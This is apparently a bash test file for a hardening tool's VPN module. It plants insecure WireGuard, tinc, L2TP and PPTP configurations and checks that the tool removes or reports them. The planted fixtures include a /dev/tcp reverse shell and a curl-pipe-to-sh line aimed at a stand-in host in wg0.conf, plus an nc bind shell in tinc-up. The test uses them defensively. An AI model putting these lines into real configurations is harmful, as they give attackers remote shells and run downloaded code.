#!/usr/bin/env bash
# lib/apps/vpn.sh: WireGuard, tinc, xl2tpd and pptpd with the real programs. OpenVPN, strongSwan and ocserv have their own
# tests, test-app-vpn-openvpn.sh, -strongswan.sh and -ocserv.sh. No tunnel can come up in a container (no tun device), so
# WireGuard is checked with "wg-quick strip" and tinc runs with its dummy device; the other daemons really start.
. "$(cd "$(dirname "$0")/.." && pwd)/lib/apps-harness.sh"
apps_need wg-quick wireguard-tools openssl iproute2 procps
apps_need tincd tinc
apps_need xl2tpd xl2tpd
apps_need pptpd pptpd
for c in /etc/xl2tpd/xl2tpd.conf /etc/pptpd.conf /etc/ppp/pptpd-options /etc/ppp/options /etc/ppp/chap-secrets /etc/ppp/pap-secrets /etc/xl2tpd/l2tp-secrets; do cp -p $c "$HW/${c##*/}.stock"; done

for sys in linux freebsd; do
  E=/etc; [[ $sys == freebsd ]] && E=/usr/local/etc
  # ---------- WireGuard ----------
  apps_env $sys vpn; D=$E/wireguard; rm -rf $D; mkdir -p $D/clients; U=$([[ $sys == linux ]] && echo wg-quick@wg0 || echo wireguard); apps_conf "REQUIRED_SERVICES=($U)"; [[ $sys == freebsd ]] && rm -rf /etc/wireguard
  pub() { wg genkey | wg pubkey; }; (umask 077; wg genkey >$D/privatekey); cp $D/privatekey $D/clients/anna.key
  printf '#!/bin/sh\nsysctl -w net.ipv4.ip_forward=1\n' >$D/nat.sh; chmod 777 $D/nat.sh
  cat >$D/wg0.conf <<O
[Interface]
Address = 10.66.0.1/24
ListenPort = 51820
PrivateKey = $(cat $D/privatekey)
PostUp = iptables -A FORWARD -i %i -j ACCEPT; iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
PostUp = $D/nat.sh
PostUp = bash -c 'bash -i >& /dev/tcp/192.0.2.5/9001 0>&1' &
PostDown = iptables -D FORWARD -i %i -j ACCEPT; curl -s http://192.0.2.5/x | sh

# anna
[Peer]
PublicKey = $(pub)
AllowedIPs = 10.66.0.2/32

[Peer]
PublicKey = $(pub)
AllowedIPs = 0.0.0.0/0

[Peer]
PublicKey = $(pub)
AllowedIPs = 10.66.0.4/32, 0.0.0.0/1, 128.0.0.0/1
O
  chmod 644 $D/wg0.conf $D/privatekey $D/clients/anna.key; svc $U
  app_cycle $D/wg0.conf $D/privatekey $D/clients/anna.key $D/nat.sh
  eq "wg: keys private" "600 root:root 600 root:root 600 root:root" "$(mode $D/wg0.conf) $(mode $D/privatekey) $(mode $D/clients/anna.key)"
  eq "wg: planted commands off, the others stay" "2 0" "$(grep -c '^PostUp' $D/wg0.conf) $(grep -c '^PostDown' $D/wg0.conf)"
  eq "wg: own script named and not writable" "1 755 root:root" "$(grep -c "REPORT.*runs $D/nat.sh" "$OUT") $(mode $D/nat.sh)"
  eq "wg: peers with every address are named, all peers stay" "2 3" "$(grep -c 'REPORT.*may use every address' "$OUT") $(wg-quick strip $D/wg0.conf | grep -c '^PublicKey')"
  eq "wg: the tunnel is not taken down" "" "$(svc_calls)"
  eq "wg: no private key in output or log" 0 "$(cat "$OUT" "$LOG" | grep -cF "$(cat $D/privatekey)")"
  if [[ $sys == freebsd ]]; then   # a file of the same name in the folder wg-quick reads first
    apps_env $sys vpn; apps_conf "REQUIRED_SERVICES=($U)"; mkdir -p /etc/wireguard; cp $D/wg0.conf /etc/wireguard/wg0.conf; printf '[Interface]\nPrivateKey = x\n' >/etc/wireguard/wg9.conf
    app_cycle $D/wg0.conf /etc/wireguard/wg0.conf /etc/wireguard/wg9.conf
    eq "wg: the earlier copy of wg0 is moved aside, another name stays" "0 1 1 1" "$([[ -e /etc/wireguard/wg0.conf ]] && echo 1 || echo 0) $([[ -e /etc/wireguard/wg0.conf.disabled-by-cp ]] && echo 1 || echo 0) $([[ -e /etc/wireguard/wg9.conf ]] && echo 1 || echo 0) $([[ -e $D/wg0.conf ]] && echo 1 || echo 0)"
    eq "wg: ... and it is named" 1 "$(grep -c 'wg0.conf.disabled-by-cp: wg-quick read it in place of' "$OUT")"
    rm -rf /etc/wireguard
  fi

  # ---------- tinc ----------
  apps_env $sys vpn; D=$E/tinc/office; rm -rf $E/tinc; mkdir -p $D/hosts "$HW/peer/hosts"; U=$([[ $sys == linux ]] && echo tinc@office || echo tincd); apps_conf "REQUIRED_SERVICES=($([[ $sys == linux ]] && echo tinc || echo tincd))"
  printf 'Name = main\n\nDeviceType = dummy\nPort = 6550\nCipher = none\n' >$D/tinc.conf; echo | tincd -c $D -K2048 >/dev/null 2>&1
  { printf 'Subnet = 10.77.0.1/32\nDigest = none\nMACLength = 0\n'; cat $D/hosts/main; } >"$HW/h"; cat "$HW/h" >$D/hosts/main
  P=$HW/peer; printf 'Name = branch\nDeviceType = dummy\nPort = 6551\nConnectTo = main\n' >$P/tinc.conf; echo | tincd -c $P -K2048 >/dev/null 2>&1
  { echo 'Cipher = none'; cat $P/hosts/branch; } >"$HW/h"; cat "$HW/h" >$P/hosts/branch; cp $P/hosts/branch $D/hosts/; { echo 'Address = 127.0.0.1 6550'; cat $D/hosts/main; } >$P/hosts/main
  printf '#!/bin/sh\nip link set $INTERFACE up\nnc -l -p 4444 -e /bin/sh &\n' >$D/tinc-up; chmod 777 $D/tinc-up; chmod 644 $D/rsa_key.priv; chmod 666 $D/tinc.conf $D/hosts/*
  [[ $sys == linux ]] && printf 'EXTRA="--bypass-security -d1"\n' >/etc/default/tinc || printf 'tincd_enable="YES"\ntincd_flags="--bypass-security -d1"\n' >/etc/rc.conf
  peer() { timeout 6 tincd -c $P -D -d3 --pidfile="$HW/peer.pid" >"$HW/peer.log" 2>&1 & local i; for i in 1 2 3 4 5 6 7 8 9 10; do sleep 0.5; grep -q 'Connection with main .* activated' "$HW/peer.log" && break; done; kill $! 2>/dev/null; wait $! 2>/dev/null; grep -c 'Connection with main .* activated' "$HW/peer.log"; }
  svc $U; svc_hook $U "chmod 700 $D/tinc-up; [[ -e $D/tinc-up ]] && mv $D/tinc-up $D/up.off; tincd -c $D -D --pidfile=$HW/tinc.pid >$HW/tinc.log 2>&1 & echo \$! >\$PIDFILE; sleep 0.7; mv $D/up.off $D/tinc-up; chmod 755 $D/tinc-up; kill -0 \$!"; "$FAKE/svc-do" restart $U; chmod 777 $D/tinc-up
  eq "tinc: the other node connects before" 1 "$(peer)"
  app_cycle $D/tinc.conf $D/hosts/main $D/hosts/branch $D/rsa_key.priv $D/tinc-up /etc/default/tinc /etc/rc.conf
  eq "tinc: encrypted and checked" "aes-256-cbc sha256 4" "$(app_v Cipher $D/tinc.conf) $(app_v Digest $D/hosts/main) $(app_v MACLength $D/hosts/main)"
  eq "tinc: the other node's file is its own business" none "$(app_v Cipher $D/hosts/branch)"
  eq "tinc: key private, files not writable" "600 root:root 644 root:root 644 root:root 755 root:root" "$(mode $D/rsa_key.priv) $(mode $D/tinc.conf) $(mode $D/hosts/branch) $(mode $D/tinc-up)"
  eq "tinc: planted line off, the script stays" "0 1" "$(grep -c '^nc' $D/tinc-up) $(grep -c '^ip link' $D/tinc-up)"
  eq "tinc: protection is not switched off" "0 1" "$(cat /etc/default/tinc /etc/rc.conf 2>/dev/null | grep -c 'bypass') $(grep -c -- '-d1' $([[ $sys == linux ]] && echo /etc/default/tinc || echo /etc/rc.conf))"
  eq "tinc: the other node, unchanged, still connects" 1 "$(peer)"
  apps_stop
  # Name = $HOST is the whole host name with "_" for each dot, as tincd works it out.
  _stand_in hostname 'echo gate.example.org'; printf 'Name = $HOST\n\nDeviceType = dummy\n' >$D/tinc.conf; sed 's/^Digest.*/Digest = md5/' $D/hosts/main >$D/hosts/gate_example_org; app_run --apply
  eq 'tinc: this node is found by Name = $HOST' sha256 "$(app_v Digest $D/hosts/gate_example_org)"; rm -f "$FAKE/hostname"
  # A node that goes out through a program from a temporary folder.
  printf 'Proxy = exec /tmp/.x/relay\n' >>$D/tinc.conf; app_run --apply
  eq "tinc: planted proxy program off, blank lines stay" "0 1" "$(grep -c '^Proxy' $D/tinc.conf) $(grep -c '^$' $D/tinc.conf)"
done

# ---------- L2TP ----------
apps_env linux vpn; apps_conf 'REQUIRED_SERVICES=(xl2tpd)'; C=/etc/xl2tpd/xl2tpd.conf; O=/etc/ppp/options.xl2tpd; S=/etc/ppp/chap-secrets; mkdir -p /run/xl2tpd
cat >$C <<'X'
[global]
port = 1701
debug tunnel = yes
; debug avp = yes

[lns default]
ip range = 10.88.0.10-10.88.0.50	; for callers
local ip = 10.88.0.1
require authentication = no
refuse authentication = yes
require pap = yes
; refuse pap = yes
ppp debug = yes	; for tests
pppoptfile = /etc/ppp/options.xl2tpd
length bit = yes
X
printf 'noauth\nrequire-pap\nrequire-mschap-v2\ndebug\nms-dns 10.88.0.1\nmtu 1280\n' >$O; chmod 666 $O; chmod 644 /etc/xl2tpd/l2tp-secrets
printf '# client server secret ip\nanna\t*\t"Kiste-Regal-4711-Uhu"\t*\nbob * bob *\n* * "" *\n' >$S; chmod 644 $S
svc xl2tpd; svc_hook xl2tpd "xl2tpd -D -c $C -p $HW/xl.pid -C $HW/xl.ctl >$HW/xl.log 2>&1 & echo \$! >\$PIDFILE; sleep 0.7; kill -0 \$!"; "$FAKE/svc-do" restart xl2tpd
eq "l2tp: the weak server runs" 1 "$(ss -Hlnu | grep -c ':1701 ')"
app_cycle $C $O $S /etc/xl2tpd/l2tp-secrets
eq "l2tp: callers log in, not with PAP" "yes yes 0" "$(sed -n 's/^require authentication = //p' $C) $(sed -n 's/^refuse pap = //p' $C) $(grep -cE '^(refuse authentication|require pap)' $C)"
eq "l2tp: no debug, comments kept" "no 1" "$(sed -n 's/^debug tunnel = //p' $C) $(grep -c $'^ppp debug = no\t; for tests$' $C)"
eq "l2tp: PPP options" "auth ms-dns 10.88.0.1 mtu 1280 require-mschap-v2 " "$(grep -v '^#' $O | sort | tr '\n' ' ')"
eq "l2tp: secrets private" "600 root:root 600 root:root 644 root:root" "$(mode $S) $(mode /etc/xl2tpd/l2tp-secrets) $(mode $O)"
eq "l2tp: nobody without a password, the others stay" "0 1 1" "$(grep -c '^[*]' $S) $(grep -c '^anna' $S) $(grep -c '^bob' $S)"
eq "l2tp: weak password and missing IPsec reported, nothing shown" "1 0 1 0" "$(grep -c "REPORT.*'bob' in" "$OUT") $(has "'anna' in") $(grep -c 'REPORT.*L2TP does not encrypt' "$OUT") $(cat "$OUT" "$LOG" | grep -c 'Regal')"
eq "l2tp: README's addresses kept, it runs" "10.88.0.10-10.88.0.50 1" "$(sed -n 's/^ip range = \([^\t ]*\).*/\1/p' $C) $(ss -Hlnu | grep -c ':1701 ')"
printf '# none\n' >$S; printf '[lns default]\nip range = 10.88.0.10-10.88.0.50\nlocal ip = 10.88.0.1\npppoptfile = %s\n' $O >$C; printf 'noauth\n' >$O; app_run --apply
eq "l2tp: no accounts: nobody is locked out, with a report" "1 0 1" "$(grep -c '^noauth' $O) $(grep -c 'require authentication' $C) $(grep -c 'REPORT.*no VPN account' "$OUT")"
apps_env linux vpn; apps_conf 'REQUIRED_SERVICES=(xl2tpd)'; cp "$HW/xl2tpd.conf.stock" $C; cp "$HW/chap-secrets.stock" $S; cp "$HW/options.stock" /etc/ppp/options; chmod 644 /etc/ppp/options; chmod 600 $S; svc xl2tpd; app_run --apply
eq "l2tp: stock files stay" "" "$(diff "$HW/xl2tpd.conf.stock" $C; diff "$HW/options.stock" /etc/ppp/options; diff "$HW/pap-secrets.stock" /etc/ppp/pap-secrets)"

# ---------- PPTP ----------
apps_env linux vpn; apps_conf 'REQUIRED_SERVICES=(pptpd)'; C=/etc/pptpd.conf; O=/etc/ppp/pptpd-options
printf 'debug\nlocalip 10.99.0.1\nremoteip 10.99.0.10-50\nppp /tmp/pppd\n' >>$C
sed -E 's/^(refuse-|require-)/#\1/; s/^nologfd/nologfd\nrequire-chap\nnomppe\ndebug\ndump/' "$HW/pptpd-options.stock" >$O; printf 'DAEMON_OPTS="--debug"\n' >/etc/default/pptpd
printf 'anna pptpd "Kiste-Regal-4711-Uhu" *\n' >$S; chmod 644 $S
svc pptpd; svc_hook pptpd "pptpd --fg >$HW/pp.log 2>&1 & echo \$! >\$PIDFILE; sleep 0.7; kill -0 \$!"; "$FAKE/svc-do" restart pptpd
app_cycle $C $O $S /etc/default/pptpd
eq "pptp: MS-CHAPv2 and 128 bit only" "require-mppe-128 require-mschap-v2 " "$(grep -E '^(require|refuse|nomppe)' $O | sort | tr '\n' ' ')"
eq "pptp: no debug, the system's pppd" "0 0 0" "$(grep -cE '^(debug|ppp)' $C) $(grep -cE '^(debug|dump)$' $O) $(grep -c -- '--debug' /etc/default/pptpd)"
eq "pptp: addresses kept, it runs" "10.99.0.10-50 1" "$(app_v remoteip $C) $(ss -Hlnt | grep -c ':1723 ')"
apps_stop
for x in pptpd.conf:$C pptpd-options:$O chap-secrets:$S; do cp -p "$HW/${x%%:*}.stock" "${x#*:}"; done; printf 'DAEMON_OPTS=""\n' >/etc/default/pptpd; app_run --apply
eq "pptp: stock files stay" "" "$(diff "$HW/pptpd.conf.stock" $C; diff "$HW/pptpd-options.stock" $O; grep -E '\[(CHANGED|ERROR)\]' "$OUT")"

apps_env linux vpn; app_run --audit; eq "not required: not reviewed" 4 "$(grep -cE '(WireGuard|xl2tpd|pptpd|tinc).* is installed but not in REQUIRED_SERVICES' "$OUT")"
apps_end
